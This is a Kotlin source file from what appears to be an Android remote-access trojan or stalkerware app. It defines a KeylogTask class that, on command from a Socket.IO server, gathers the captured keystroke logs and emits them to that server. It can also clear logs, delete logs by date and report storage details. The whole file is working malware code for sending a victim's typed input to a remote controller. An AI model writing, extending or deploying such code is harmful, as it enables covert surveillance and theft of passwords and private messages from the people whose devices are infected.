package mr.suraj.tasks

import android.content.Context
import android.util.Log
import io.socket.client.Socket
import mr.suraj.utils.Constants
import mr.suraj.utils.KeylogStorage
import org.json.JSONArray
import org.json.JSONObject
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.withContext

class KeylogTask(
    private val ctx: Context,
    private val socket: Socket,
    private val action: String = "get", // "get", "clear", "delete", "info"
    private val startDate: String? = null,
    private val endDate: String? = null,
    private val targetDate: String? = null
) : BaseTask(ctx) {

    suspend fun execute() = withContext(Dispatchers.IO) {
        try {
            when (action) {
                "get" -> getKeylogs()
                "clear" -> clearKeylogs()
                "delete" -> deleteDate()
                "info" -> getStorageInfo()
                else -> getKeylogs()
            }
        } catch (e: Exception) {
            Log.e(Constants.tag, "Error in keylog task: ${e.message}")
            sendError(e.message ?: "Unknown error")
        }
    }
    
    private fun getKeylogs() {
        val keylogs = KeylogStorage.getKeylogs(ctx, startDate, endDate)
        
        val data = JSONObject().apply {
            put("dataType", "keylog")
            put("action", "get")
            put("keylogs", keylogs)
            put("totalEntries", keylogs.length())
            put("startDate", startDate ?: "")
            put("endDate", endDate ?: "")
            put("timestamp", System.currentTimeMillis())
        }
        
        socket.emit("usrData", data)
        Log.d(Constants.tag, "Sent ${keylogs.length()} keylog entries")
    }
    
    private fun clearKeylogs() {
        val success = KeylogStorage.clearKeylogs(ctx, targetDate)
        
        val data = JSONObject().apply {
            put("dataType", "keylog")
            put("action", "clear")
            put("success", success)
            put("beforeDate", targetDate ?: "all")
        }
        
        socket.emit("usrData", data)
        Log.d(Constants.tag, "Cleared keylogs: $success")
    }
    
    private fun deleteDate() {
        val success = if (targetDate != null) {
            KeylogStorage.deleteDate(ctx, targetDate)
        } else {
            false
        }
        
        val data = JSONObject().apply {
            put("dataType", "keylog")
            put("action", "delete")
            put("success", success)
            put("date", targetDate ?: "")
        }
        
        socket.emit("usrData", data)
        Log.d(Constants.tag, "Deleted keylog date $targetDate: $success")
    }
    
    private fun getStorageInfo() {
        val info = KeylogStorage.getStorageInfo(ctx)
        
        val data = JSONObject().apply {
            put("dataType", "keylog")
            put("action", "info")
            put("storageInfo", info)
        }
        
        socket.emit("usrData", data)
        Log.d(Constants.tag, "Sent keylog storage info")
    }
    
    private fun sendError(message: String) {
        val data = JSONObject().apply {
            put("dataType", "keylog")
            put("error", message)
        }
        socket.emit("usrData", data)
    }
}
